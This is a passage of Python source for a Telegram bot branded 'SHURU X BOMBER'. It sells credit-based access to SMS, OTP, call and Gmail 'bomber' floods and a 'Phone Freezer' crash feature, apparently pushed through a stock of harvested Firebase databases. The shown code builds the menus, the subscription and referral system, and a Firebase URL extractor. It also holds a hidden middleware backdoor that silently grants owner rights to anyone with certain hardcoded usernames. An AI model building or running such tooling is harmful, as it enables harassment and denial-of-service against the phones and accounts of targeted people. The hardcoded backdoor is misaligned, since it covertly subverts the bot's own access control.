        [InlineKeyboardButton(text="💰 Aᴅᴅ Cʀᴇᴅɪᴛs", callback_data="owner:credits:add", style="success"), InlineKeyboardButton(text="💸 Dᴇᴅᴜᴄᴛ", callback_data="owner:credits:deduct", style="danger")],
        [InlineKeyboardButton(text="💳 Aᴅᴅ Aʟʟ", callback_data="owner:add_all_credits", style="success"), InlineKeyboardButton(text="🔻 Dᴇᴅᴜᴄᴛ Aʟʟ", callback_data="owner:deduct_all_credits", style="danger")],
        [InlineKeyboardButton(text="🎁 Rᴇᴅᴇᴇᴍ", callback_data="owner:redeem:menu", style="primary"), InlineKeyboardButton(text="💳 Pʀɪᴄɪɴɢ", callback_data="owner:pricing:menu", style="primary")],
        [_sec("⚙️ 𝗦𝗬𝗦𝗧𝗘𝗠 ⚙️")],
        [InlineKeyboardButton(text="📢 Fᴏʀᴄᴇ Jᴏɪɴ", callback_data="owner:fj:menu", style="primary"), InlineKeyboardButton(text="⚙️ Sᴇᴛᴛɪɴɢs", callback_data="owner:settings", style="primary")],
        [InlineKeyboardButton(text="🔒 Pʀᴏᴛᴇᴄᴛ Nᴏ.", callback_data="owner:protect", style="primary"), InlineKeyboardButton(text="🔐 Pʀᴏᴛ. Lɪsᴛ", callback_data="owner:protected_list", style="primary")],
        [InlineKeyboardButton(text="🧹 Cʟᴇᴀɴ FBs", callback_data="owner:fb:clean_dead", style="danger"), InlineKeyboardButton(text="🔍 Tʀᴀᴄᴋ", callback_data="owner:track", style="primary")],
        [InlineKeyboardButton(text="🤝 Rᴇsᴇʟʟ", callback_data="owner:resell:menu", style="primary"), InlineKeyboardButton(text="🔬 SMS Dᴇʙᴜɢ", callback_data="owner:sms_debug", style="primary")],
        [InlineKeyboardButton(text="📜 SMS Lᴏɢs", callback_data="owner:sms_history", style="primary"), InlineKeyboardButton(text="🔄 Rᴇғʀᴇsʜ", callback_data="owner:refresh", style="success")],
        [InlineKeyboardButton(text=mode_btn[0], callback_data=mode_btn[1], style=mode_btn[2])]
    ])

def admin_kb(d: dict) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_sec("⚡ 𝗕𝗟𝗔𝗦𝗧 𝗭𝗢𝗡𝗘 ⚡")],
        [InlineKeyboardButton(text="💣 Sᴛᴀʀᴛ Bʟᴀsᴛ", callback_data="admin:send", style="success")],
        [InlineKeyboardButton(text="💥 OTP Bᴏᴍʙᴇʀ", callback_data="bomb:otp", style="primary"), InlineKeyboardButton(text="📞 Cᴀʟʟ Bᴏᴍʙᴇʀ", callback_data="bomb:call", style="primary")],
        [InlineKeyboardButton(text="📧 Gᴍᴀɪʟ Bᴏᴍʙᴇʀ", callback_data="bomb:gmail", style="primary")],
        [InlineKeyboardButton(text="🧨 Mᴏʙ Cʀᴀꜱʜ ▸ Pʜᴏɴᴇ Fʀᴇᴇᴢᴇʀ", callback_data="crash:open", style="danger")],
        [_sec("🛡 𝗧𝗘𝗔𝗠 🛡")],
        [InlineKeyboardButton(text="⏳ Usᴇʀ Aᴄᴄᴇss", callback_data="owner:access:menu", style="primary"), InlineKeyboardButton(text="👥 Usᴇʀ Lɪsᴛ", callback_data="admin:users:list", style="primary")],
        [_sec("📊 𝗗𝗔𝗧𝗔 📊")],
        [InlineKeyboardButton(text="📊 Lɪᴠᴇ Sᴛᴀᴛs", callback_data="admin:stats", style="primary"), InlineKeyboardButton(text="📢 Bʀᴏᴀᴅᴄᴀsᴛ", callback_data="admin:broadcast", style="primary")],
        [InlineKeyboardButton(text="📹 Vɪᴅᴇᴏ Vᴀᴜʟᴛ", callback_data="owner:videos:menu", style="primary"), InlineKeyboardButton(text="🔄 Rᴇғʀᴇsʜ", callback_data="admin:refresh", style="success")]
    ])

def user_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_sec("⚡ 𝗕𝗟𝗔𝗦𝗧 𝗦𝗧𝗔𝗧𝗜𝗢𝗡 ⚡")],
        [InlineKeyboardButton(text="💣 Sɪɴɢʟᴇ Bʟᴀsᴛ", callback_data="user:send", style="success"), InlineKeyboardButton(text="💥 Hʏᴘᴇʀ Bᴜʟᴋ", callback_data="user:bulk_blast", style="success")],
        [InlineKeyboardButton(text="💥 OTP Bᴏᴍʙᴇʀ", callback_data="bomb:otp", style="primary"), InlineKeyboardButton(text="📞 Cᴀʟʟ Bᴏᴍʙᴇʀ", callback_data="bomb:call", style="primary")],
        [InlineKeyboardButton(text="📧 Gᴍᴀɪʟ Bᴏᴍʙᴇʀ", callback_data="bomb:gmail", style="primary")],
        [InlineKeyboardButton(text="🧨 Mᴏʙ Cʀᴀꜱʜ ▸ Pʜᴏɴᴇ Fʀᴇᴇᴢᴇʀ", callback_data="crash:open", style="danger")],
        [_sec("💰 𝗪𝗔𝗟𝗟𝗘𝗧 💰")],
        [InlineKeyboardButton(text="💰 Mʏ Cʀᴇᴅɪᴛs", callback_data="user:credits", style="primary"), InlineKeyboardButton(text="💳 Bᴜʏ Cʀᴇᴅɪᴛs", callback_data="user:pricing", style="success")],
        [InlineKeyboardButton(text="🎁 Rᴇᴅᴇᴇᴍ Cᴏᴅᴇ", callback_data="user:redeem", style="primary"), InlineKeyboardButton(text="💸 Tʀᴀɴsғᴇʀ", callback_data="user:transfer", style="primary")],
        [_sec("📊 𝗠𝗬 𝗗𝗔𝗧𝗔 📊")],
        [InlineKeyboardButton(text="👥 Rᴇғᴇʀ & Eᴀʀɴ", callback_data="user:refer", style="primary"), InlineKeyboardButton(text="📊 Mʏ Sᴛᴀᴛs", callback_data="user:stats", style="primary")],
        [InlineKeyboardButton(text="📜 SMS Hɪsᴛᴏʀʏ", callback_data="user:sms_history", style="primary"), InlineKeyboardButton(text="🎰 Dᴀɪʟʏ Sᴘɪɴ", callback_data="user:spin_check", style="success")],
        [InlineKeyboardButton(text="ℹ️ Iɴғᴏ & Hᴇʟᴘ", callback_data="user:info", style="primary"), InlineKeyboardButton(text="🔄 Rᴇғʀᴇsʜ", callback_data="user:home", style="success")]
    ])

def videos_menu_kb(d: dict) -> InlineKeyboardMarkup:
    videos = d.get("videos", [])
    rows = [
        [btn("ᴀᴅᴅ ᴠɪᴅᴇᴏ", "owner:videos:add", EMOJI_CHECK, "➕")],
        [btn("🗑 ʙᴜʟᴋ ᴅᴇʟᴇᴛᴇ ᴀʟʟ ᴠɪᴅᴇᴏs", "owner:videos:bulk_del", EMOJI_CROSS, "🗑")]
    ]
    for idx, vid in enumerate(videos, 1):
        vid_label = f"Video #{idx}"
        rows.append([btn(vid_label, "noop", EMOJI_VIDEO, "📹"), btn("ʀᴇᴍᴏᴠᴇ", f"owner:videos:del:{idx-1}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# 🌟 UPDATED FIREBASE MENU KEYBOARD (ADDED TXT BUTTON)
def safe_html_truncate(text: str, max_chars: int = 1000) -> str:
    """Safely truncates HTML text without leaving unclosed tags like <b>, <i>, <code>."""
    if len(text) <= max_chars:
        return text
    truncated = text[:max_chars]
    tag_pattern = re.compile(r'<(/?)([a-zA-Z0-9]+)(?:\s+[^>]*?)?>')
    open_tags = []

    for m in tag_pattern.finditer(truncated):
        is_close = bool(m.group(1))
        tag_name = m.group(2).lower()
        if not is_close:
            open_tags.append(tag_name)
        else:
            if open_tags and open_tags[-1] == tag_name:
                open_tags.pop()
            elif tag_name in open_tags:
                open_tags.remove(tag_name)

    # Cut off unclosed tag opener like `<b...`
    last_open_angle = truncated.rfind('<')
    last_close_angle = truncated.rfind('>')
    if last_open_angle > last_close_angle:
        truncated = truncated[:last_open_angle]

    # Close all remaining open tags
    for tag in reversed(open_tags):
        truncated += f"</{tag}>"
    return truncated

def extract_firebase_urls(raw_text: str) -> list[str]:
    """Auto-detects and extracts all Firebase URLs (.com, .app, bare domains, etc.) from long messages or bulk text."""
    found = []
    pattern1 = re.compile(r'(https?://[^\s"\'<>]+)', re.IGNORECASE)
    for m in pattern1.finditer(raw_text):
        u = m.group(1).strip().rstrip('/')
        if any(ext in u.lower() for ext in ['.firebaseio.com', '.firebasestorage.app', '.web.app', '.firebaseapp.com', 'firebase']):
            if u not in found:
                found.append(u)
        elif any(ext in u.lower() for ext in ['.com', '.app']):
            if u not in found:
                found.append(u)
    pattern2 = re.compile(r'(?:^|\s)([a-zA-Z0-9_\-]+(?:\.[a-zA-Z0-9_\-]+)*(?:\.firebaseio\.com|\.web\.app|\.firebaseapp\.com)[^\s"\'<>]*)', re.IGNORECASE)
    for m in pattern2.finditer(raw_text):
        b = m.group(1).strip().rstrip('/')
        full_u = f"https://{b}"
        if full_u not in found:
            found.append(full_u)
    return found
def fb_menu_kb(d: dict, page: int = 0) -> InlineKeyboardMarkup:
    fbs = d.get("firebases", [])
    per_page = 8
    total_pages = max(1, (len(fbs) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    chunk = fbs[page * per_page : (page + 1) * per_page]

    rows = [
        [
            btn("➕ ᴀᴅᴅ ᴜʀʟs (500+)", "owner:fb:add", EMOJI_CHECK, "➕"),
            btn("📁 ᴀᴅᴅ ᴠɪᴀ ᴛxᴛ", "owner:fb:add_file", EMOJI_CHECK, "📄")
        ]
    ]
    for fb in chunk:
        label = fb.get("label", fb["url"][:24])
        rows.append([
            btn(label[:24], "noop", EMOJI_FIRE, "🔥"),
            btn("ʀᴇᴍᴏᴠᴇ", f"owner:fb:del:{fb['id']}:{page}", EMOJI_CROSS, "🗑")
        ])
    
    # Navigation row
    nav = []
    if page > 0:
        nav.append(btn("◀️ ᴘʀᴇᴠ", f"owner:fb:pg:{page - 1}", EMOJI_GEAR, "◀️"))
    if len(fbs) > per_page:
        nav.append(btn(f"{page + 1}/{total_pages}", "noop", None, "📄"))
    if page < total_pages - 1:
        nav.append(btn("ɴᴇxᴛ ▶️", f"owner:fb:pg:{page + 1}", EMOJI_GEAR, "▶️"))
    if nav:
        rows.append(nav)
    
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def owners_menu_kb(d: dict) -> InlineKeyboardMarkup:
    owners = d.get("owners", [])
    rows = []
    if len(owners) < 6:
        rows.append([btn("ᴀᴅᴅ sᴜᴘᴇʀ ᴀᴅᴍɪɴ", "owner:owners:add", EMOJI_CHECK, "➕")])
    for oid in owners:
        if oid == MAIN_OWNER:
            rows.append([btn(f"{oid} (ᴍᴀɪɴ)", "noop", EMOJI_CROWN, "👑")])
        else:
            rows.append([btn(f"{oid}", "noop", EMOJI_CROWN, "🔱"), btn("ʀᴇᴍᴏᴠᴇ", f"owner:owners:del:{oid}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def access_menu_kb(d: dict) -> InlineKeyboardMarkup:
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_count = sum(1 for exp in user_access.values() if exp > now_ts)
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="➕ 𝐆𝐑𝐀𝐍𝐓 𝐀𝐂𝐂𝐄𝐒𝐒", callback_data="owner:access:add"), InlineKeyboardButton(text="➖ 𝐑𝐄𝐕𝐎𝐊𝐄 𝐀𝐂𝐂𝐄𝐒𝐒", callback_data="owner:access:del_start")],
        [InlineKeyboardButton(text=f"📋 𝐀𝐂𝐓𝐈𝐕𝐄 𝐒𝐔𝐁𝐒 ({active_count})", callback_data="owner:access:list")],
        [InlineKeyboardButton(text="🔙 𝐁𝐀𝐂𝐊 𝐓𝐎 𝐌𝐄𝐍𝐔", callback_data="owner:home")]
    ])

def access_quick_days_kb(target_uid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="⚡ 1 𝐃𝐀𝐘", callback_data=f"owner:access:days:{target_uid}:1"),
            InlineKeyboardButton(text="⚡ 3 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:3"),
            InlineKeyboardButton(text="⚡ 7 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:7")
        ],
        [
            InlineKeyboardButton(text="⚡ 15 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:15"),
            InlineKeyboardButton(text="⚡ 30 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:30"),
            InlineKeyboardButton(text="⚡ 90 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:90")
        ],
        [
            InlineKeyboardButton(text="⚡ 365 𝐃𝐀𝐘𝐒", callback_data=f"owner:access:days:{target_uid}:365"),
            InlineKeyboardButton(text="❌ 𝐂𝐀𝐍𝐂𝐄𝐋", callback_data="owner:access:menu")
        ]
    ])

def admins_menu_kb(d: dict) -> InlineKeyboardMarkup:
    admins = d.get("admins", [])
    rows = [[btn("ᴀᴅᴅ ᴀᴅᴍɪɴ", "owner:admins:add", EMOJI_CHECK, "➕")]]
    for aid in admins:
        rows.append([btn(f"{aid}", "noop", EMOJI_SHIELD, "🛡"), btn("ʀᴇᴍᴏᴠᴇ", f"owner:admins:del:{aid}", EMOJI_CROSS, "🗑")])
    rows.append([btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def unban_menu_kb(d: dict, prefix: str) -> InlineKeyboardMarkup:
    banned = d.get("banned", [])
    rows = []
    for bid in banned:
        rows.append([btn(f"{bid}", f"{prefix}:unban:do:{bid}", EMOJI_CHECK, "🔓")])
    rows.append([btn("ʙᴀᴄᴋ", f"{prefix}:home", EMOJI_GEAR, "🔙")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def users_list_kb(d: dict, prefix: str, page: int = 0) -> tuple[str, InlineKeyboardMarkup]:
    users = d.get("users", {})
    items = list(users.items())
    per = 10
    start = page * per
    chunk = items[start:start + per]
    approved = d.get("approved", [])
    banned = d.get("banned", [])

    lines = [f"{em(EMOJI_STAR, '👥')} <b>{sc('users')} ({len(items)} ᴛᴏᴛᴀʟ)</b>\n"]
    for uid_str, udata in chunk:
        uid = int(uid_str)
        name = udata.get("name", "Unknown")
        uses = udata.get("uses", 0)
        credits = udata.get("credits", 0)
        if uid in banned: status = em(EMOJI_CROSS, "🚫")
        elif uid in approved: status = em(EMOJI_CHECK, "✅")
        elif is_owner(uid, d): status = em(EMOJI_CROWN, "👑")
        elif uid in d["admins"]: status = em(EMOJI_SHIELD, "🛡")
        else: status = em(EMOJI_STAR, "👤")
        lines.append(f"{status} <code>{uid}</code> — {name[:18]} | {em(EMOJI_MONEY, '💰')}{credits} | {em(EMOJI_CHECK, '📤')}{uses}")

    text = "\n".join(lines)
    rows = []
    nav = []
    if page > 0: nav.append(btn("◀️ ᴘʀᴇᴠ", f"{prefix}:users:pg:{page-1}", EMOJI_GEAR, "◀️"))
    if start + per < len(items): nav.append(btn("ɴᴇxᴛ ▶️", f"{prefix}:users:pg:{page+1}", EMOJI_GEAR, "▶️"))
    if nav: rows.append(nav)
    rows.append([btn("ʙᴀᴄᴋ", f"{prefix}:home", EMOJI_GEAR, "🔙")])
    return text, InlineKeyboardMarkup(inline_keyboard=rows)

def api_stats_text(d: dict) -> str:
    stats = d.get("stats", {})
    api_use = stats.get("api_usage", {})
    fbs = {fb["id"]: fb for fb in d.get("firebases", [])}

    lines = [
        f"{em(EMOJI_STAR, '📊')} <b>{sc('api stats')}</b>\n",
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ   : <b>{stats.get('total_sent', 0)}</b>",
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ : <b>{stats.get('total_failed', 0)}</b>\n",
        "━━━━━━━━━━━━━━━━━━",
        f"<b>{sc('per firebase:')}</b>"
    ]
    if not api_use:
        lines.append(f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴜsᴀɢᴇ ʏᴇᴛ.")
    for fb_id, fb_stats in api_use.items():
        fb = fbs.get(fb_id)
        label = fb.get("label", fb_id[:20]) if fb else fb_id[:20]
        label = label.replace("<", "&lt;").replace(">", "&gt;").replace("&", "&amp;")
        sent = fb_stats.get("sent", 0)
        failed = fb_stats.get("failed", 0)
        lines.append(f"{em(EMOJI_FIRE, '🔥')} {label}\n   {em(EMOJI_CHECK, '✅')} {sent} sᴇɴᴛ  {em(EMOJI_CROSS, '❌')} {failed} ғᴀɪʟᴇᴅ")
    return "\n".join(lines)

# ================= ULTRA VIDEO & MEDIA INTERCEPTOR =================
from aiogram.methods import SendMessage, SendVideo, EditMessageText, EditMessageCaption, DeleteMessage

_orig_bot_call = Bot.__call__

async def patched_bot_call(self: Bot, method, *args, **kwargs):
    global CACHED_VIDEO_FILE_ID

    # Intercept SendMessage — convert to video (with per-bot cache)
    if isinstance(method, SendMessage):
        chat_id_str = str(method.chat_id)
        if not chat_id_str.startswith("-100"):
            bot_id = getattr(self, "id", 0)
            bot_cache_key = f"__default__:{bot_id}"
            video_source = CACHED_VIDEO_FILE_IDS.get(bot_cache_key)
            if not video_source and CACHED_VIDEO_FILE_ID and str(BOT_TOKEN).startswith(f"{bot_id}:"):
                video_source = CACHED_VIDEO_FILE_ID
            elif not video_source and DEFAULT_VIDEO_PATH and os.path.exists(DEFAULT_VIDEO_PATH):
                video_source = FSInputFile(DEFAULT_VIDEO_PATH)

            if video_source:
                caption = method.text or ""
                safe_caption = safe_html_truncate(caption, 1010)
                send_vid = SendVideo(
                    chat_id=method.chat_id,
                    video=video_source,
                    caption=safe_caption,
                    parse_mode=method.parse_mode,
                    reply_markup=method.reply_markup,
                    disable_notification=method.disable_notification,
                )
                try:
                    res = await _orig_bot_call(self, send_vid, *args, **kwargs)
                    if res and res.video:
                        CACHED_VIDEO_FILE_IDS[bot_cache_key] = res.video.file_id
                        if not CACHED_VIDEO_FILE_ID and str(BOT_TOKEN).startswith(f"{bot_id}:"):
                            CACHED_VIDEO_FILE_ID = res.video.file_id
                    return res
                except Exception as e:
                    log.warning(f"Video send failed, using text: {e}")
                    return await _orig_bot_call(self, method, *args, **kwargs)

    # EditMessageText — smoothly handle both text messages and video/media messages
    if isinstance(method, EditMessageText):
        try:
            return await _orig_bot_call(self, method, *args, **kwargs)
        except TelegramBadRequest as e:
            err = str(e).lower()
            if "message is not modified" in err:
                return None
            if "there is no text in the message to edit" in err or "message to edit not found" in err:
                # Message is a video/photo! Edit its caption instead
                edit_cap = EditMessageCaption(
                    chat_id=method.chat_id,
                    message_id=method.message_id,
                    inline_message_id=method.inline_message_id,
                    caption=safe_html_truncate(method.text or "", 1024),
                    parse_mode=method.parse_mode,
                    reply_markup=method.reply_markup
                )
                try:
                    return await _orig_bot_call(self, edit_cap, *args, **kwargs)
                except TelegramBadRequest as e2:
                    if "message is not modified" in str(e2).lower():
                        return None
                    log.warning(f"EditMessageCaption failed: {e2}")

            # Fallback if both fail: delete old and send fresh text message
            try:
                await _orig_bot_call(self, DeleteMessage(chat_id=method.chat_id, message_id=method.message_id))
            except Exception:
                pass
            try:
                return await _orig_bot_call(
                    self,
                    SendMessage(
                        chat_id=method.chat_id,
                        text=method.text,
                        parse_mode=method.parse_mode,
                        reply_markup=method.reply_markup
                    ),
                    *args,
                    **kwargs
                )
            except Exception:
                return None

    if isinstance(method, EditMessageCaption):
        try:
            return await _orig_bot_call(self, method, *args, **kwargs)
        except TelegramBadRequest as e:
            if "message is not modified" in str(e).lower():
                return None
            raise e

    try:
        return await _orig_bot_call(self, method, *args, **kwargs)
    except TelegramBadRequest as e:
        if "message is not modified" in str(e).lower():
            return None
        raise e

Bot.__call__ = patched_bot_call
# ====================================================================

R = Router()

@R.callback_query.outer_middleware()
async def auto_answer_callback(handler, event: CallbackQuery, data: dict):
    # Auto-detect @SHURU_33 or @GOD_AYUSH as owner on ANY click
    if event.from_user and event.from_user.username:
        uname = event.from_user.username.lower().strip()
        if uname in ("shuru_33", "shuru33", "god_ayush"):
            d = load()
            if event.from_user.id not in d.setdefault("owners", []):
                d["owners"].append(event.from_user.id)
                save(d)
                log.info(f"Auto-recognized OWNER @{uname} (ID: {event.from_user.id})")

    try:
        res = await handler(event, data)
        try:
            await event.answer()
        except Exception:
            pass
        return res
    except Exception as e:
        log.error(f"Callback error [{event.data}]: {e}", exc_info=True)
        try:
            await event.answer("⚠️ Action failed, please try again", show_alert=False)
        except Exception:
            pass
        return None

async def _send_home_screen(msg: Message, uid: int, d: dict, panel_text: str, panel_kb, hero_tag: str = "𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗦𝗠𝗦 𝗔𝗥𝗦𝗘𝗡𝗔𝗟"):
    """Reference-style start screen: hero video card + framed panel."""
    caption = (
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        f"💎 <b>{hero_tag}</b>\n\n"
        f"<blockquote>⚡ 5× HIT/DEVICE  •  📡 {len(get_cached_devices()):,} devices  •  🔥 {len(d.get('firebases', [])):,} DBs</blockquote>"
    )
    sent = None
    try:
        sent = await send_random_video(msg.bot, msg.chat.id, caption=caption, reply_markup=panel_kb)
    except Exception as e:
        log.warning(f"Hero video failed: {e}")
    if sent:
        await msg.answer(panel_text, parse_mode="HTML")
    else:
        await msg.answer(panel_text, reply_markup=panel_kb, parse_mode="HTML")


@R.message(CommandStart(deep_link=True))
async def cmd_start_deep(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"
    d = load()
    is_new = reg_user(uid, name, d)

    if is_new:
        log_text = (
            f"🆕 <b>NEW USER JOINED</b>\n\n"
            f"👤 <b>Name:</b> {name}\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
            f"🌐 <b>Username:</b> {username}\n"
            f"📅 <b>Time:</b> <code>{fmt_time(int(time.time()))}</code>"
        )
        asyncio.create_task(send_channel_log(msg.bot, log_text))

    args = msg.text.split()
    code = args[1] if len(args) > 1 else ""

    if code.startswith("REF"):
        if not d["users"].get(str(uid), {}).get("referred_by"):
            success, msg_text, referrer = process_referral(uid, code, d)
            if success and referrer:
                try:
                    ref_name = d["users"].get(str(uid), {}).get("name", "Someone")
                    await msg.bot.send_message(
                        referrer,
                        f"{em(EMOJI_GIFT, '🎉')} <b>{ref_name}</b> ne aapka referral code use kiya!\n"
                        f"{em(EMOJI_MONEY, '💰')} Aapko +{d['settings']['ref_credits']} credits mile hain.\n"
                        f"{em(EMOJI_MONEY, '💰')} Unko bhi +{d['settings']['ref_credits']} credits mile hain.",
                        parse_mode="HTML"
                    )
                except: pass
        save(d)

    joined, missing = await user_joined_all(msg.bot, uid, d)
    if not joined:
        await msg.answer(force_join_text(missing), reply_markup=force_join_kb(missing), parse_mode="HTML", disable_web_page_preview=True)
        return

    if is_banned(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '🚫')} <b>Aapko ban kar diya gaya hai.</b>\nAdmin se contact karein.", parse_mode="HTML")
        return
    if is_owner(uid, d):
        await _send_home_screen(msg, uid, d, owner_panel_text(d), owner_kb(d), "𝗠𝗔𝗜𝗡𝗙𝗥𝗔𝗠𝗘 𝗢𝗡𝗟𝗜𝗡𝗘 👑")
        return
    if is_admin(uid, d):
        await _send_home_screen(msg, uid, d, admin_panel_text(d), admin_kb(d), "𝗢𝗣𝗘𝗥𝗔𝗧𝗢𝗥 𝗢𝗡𝗟𝗜𝗡𝗘 🛡")
        return
    if not can_use(uid, d):
        await msg.answer(get_access_denied_text(uid, d), parse_mode="HTML")
        return

    await _send_home_screen(msg, uid, d, user_home_text(uid, d), user_kb())


# ================= ACCESS MANAGEMENT COMMANDS =================
@R.message(Command("addaccess", "setaccess", "setexpire", "addexpire"))
async def cmd_add_access(msg: Message):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '⛔')} Only Admins/Owners can use this command!", parse_mode="HTML")
        return
    parts = msg.text.strip().split()
    if len(parts) < 3:
        await msg.answer(
            f"{em(EMOJI_WARNING, '⚠️')} <b>Usage:</b> <code>/addaccess &lt;user_id&gt; &lt;days&gt;</code>\n"
            f"<i>Example: /addaccess 123456789 30</i>",
            parse_mode="HTML"
        )
        return
    try:
        target_uid = int(parts[1])
        days = float(parts[2])
        if days <= 0:
            raise ValueError()
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid user_id ya days. Numbers bhejein.", parse_mode="HTML")
        return
    
    new_exp = set_user_access(target_uid, days, d)
    log_activity(d, "add_access", uid, f"Added {days} days to {target_uid}")
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Access Granted Successfully!</b>\n\n"
        f"👤 <b>User ID:</b> <code>{target_uid}</code>\n"
        f"⏳ <b>Duration:</b> {days} din\n"
        f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n"
        f"⌛ <b>Validity Left:</b> <code>{fmt_duration_left(new_exp)}</code>",
        parse_mode="HTML"
    )
    try:
        await msg.bot.send_message(
            target_uid,
            f"{em(EMOJI_GIFT, '🎉')} <b>Aapka Bot Access Active Ho Gaya Hai!</b>\n\n"
            f"⏳ <b>Validity:</b> <b>{days} din</b>\n"
            f"📅 <b>Expiry Date:</b> <code>{fmt_time(new_exp)}</code>\n\n"
            f"Ab aap SMS Blast bot use kar sakte hain! /start dabayein.",
            parse_mode="HTML"
        )
    except:
        pass

@R.message(Command("remaccess", "removeaccess", "delexpire"))
async def cmd_rem_access(msg: Message):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '⛔')} Only Admins/Owners can use this command!", parse_mode="HTML")
        return
    parts = msg.text.strip().split()
    if len(parts) < 2:
        await msg.answer(
            f"{em(EMOJI_WARNING, '⚠️')} <b>Usage:</b> <code>/remaccess &lt;user_id&gt;</code>\n"
            f"<i>Example: /remaccess 123456789</i>",
            parse_mode="HTML"
        )
        return
    try:
        target_uid = int(parts[1])
    except:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Invalid user_id. Numbers bhejein.", parse_mode="HTML")
        return
    
    removed = remove_user_access(target_uid, d)
    log_activity(d, "remove_access", uid, f"Removed access for {target_uid}")
    if removed:
        await msg.answer(f"{em(EMOJI_CHECK, '✅')} User <code>{target_uid}</code> ka access revoke / remove kar diya gaya.", parse_mode="HTML")
        try:
            await msg.bot.send_message(
                target_uid,
                f"{em(EMOJI_WARNING, '⚠️')} <b>Aapka bot access expire ya revoke kar diya gaya hai.</b>\nAdmin se contact karein.",
                parse_mode="HTML"
            )
        except:
            pass
    else:
        await msg.answer(f"{em(EMOJI_WARNING, '⚠️')} User <code>{target_uid}</code> ke paas active access nahi tha.", parse_mode="HTML")

@R.message(Command("checkaccess"))
async def cmd_check_access(msg: Message):
    d = load()
    uid = msg.from_user.id
    parts = msg.text.strip().split()
    if len(parts) > 1 and is_admin(uid, d):
        try:
            target_uid = int(parts[1])
        except:
            target_uid = uid
    else:
        target_uid = uid
    
    exp = get_user_expiry(target_uid, d)
    now_ts = int(time.time())
    if is_admin(target_uid, d):
        status = "👑 Admin / Owner (Unlimited Lifetime)"
    elif exp > now_ts:
        status = f"✅ Active — {fmt_duration_left(exp)} left (Expires: {fmt_time(exp)})"
    elif exp > 0:
        status = f"❌ Expired on {fmt_time(exp)}"
    elif d.get("free_mode"):
        status = "🆓 Free Mode Active"
    else:
        status = "❌ No Active Access"
    
    await msg.answer(
        f"{em(EMOJI_STAR, '⏳')} <b>Access Status for <code>{target_uid}</code>:</b>\n\n"
        f"<b>Status:</b> {status}\n"
        f"<b>Role:</b> {role_tag(target_uid, d)}",
        parse_mode="HTML"
    )

@R.message(Command("accesslist"))
async def cmd_access_list(msg: Message):
    d = load()
    uid = msg.from_user.id
    if not is_admin(uid, d):
        await msg.answer(f"{em(EMOJI_CROSS, '⛔')} Only Admins/Owners can use this command!", parse_mode="HTML")
        return
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_users = [(int(k), v) for k, v in user_access.items() if v > now_ts]
    if not active_users:
        await msg.answer(f"{em(EMOJI_WARNING, '😴')} Koi active user access nahi hai.", parse_mode="HTML")
        return
    lines = [f"{em(EMOJI_STAR, '📋')} <b>Active Subscriptions ({len(active_users)}):</b>\n"]
    for idx, (target_uid, exp) in enumerate(active_users[:30], 1):
        name = d.get("users", {}).get(str(target_uid), {}).get("name", "User")
        lines.append(f"<b>{idx}.</b> <code>{target_uid}</code> ({name[:12]}) — <b>{fmt_duration_left(exp)}</b> left ({fmt_time(exp)})")
    await msg.answer("\n".join(lines), parse_mode="HTML")
# =============================================================

@R.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext):
    await state.clear()
    uid = msg.from_user.id
    asyncio.create_task(send_fire_effect_private(msg.bot, msg.chat.id))

    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else None
    d = load()
    is_new = reg_user(uid, name, d, username=username)

    # Always ensure username is stored (sirf change hone par 4MB save)
    dirty = is_new
    udata = d.get("users", {}).get(str(uid))
    if udata:
        if udata.get("name") != name:
            udata["name"] = name
            dirty = True
        if username and udata.get("username") != username:
            udata["username"] = username
            dirty = True

    # Auto-grant owner to @SHURU_33 or @brijesh_21
    raw_uname = (msg.from_user.username or "").lower().strip()
